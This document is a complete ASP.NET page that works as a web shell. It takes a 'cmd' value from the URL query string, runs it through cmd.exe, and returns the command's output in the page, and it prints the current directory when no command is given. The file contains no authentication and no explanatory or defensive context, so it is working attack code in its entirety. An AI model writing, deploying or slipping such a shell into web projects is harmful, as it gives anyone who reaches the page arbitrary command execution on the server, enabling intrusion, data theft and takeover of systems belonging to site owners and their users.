<%@ Page Language="C#" %>
<%
    string cmd = Request.QueryString["cmd"];
    if(cmd != null) {
        System.Diagnostics.ProcessStartInfo psi = new System.Diagnostics.ProcessStartInfo();
        psi.FileName = "cmd.exe";
        psi.Arguments = "/c " + cmd;
        psi.RedirectStandardOutput = true;
        psi.UseShellExecute = false;
        System.Diagnostics.Process p = System.Diagnostics.Process.Start(psi);
        System.IO.StreamReader reader = p.StandardOutput;
        string output = reader.ReadToEnd();
        Response.Write("<pre>" + Server.HtmlEncode(output) + "</pre>");
    }
    else {
        Response.Write("Current Directory: " + System.IO.Directory.GetCurrentDirectory());
    }
%>
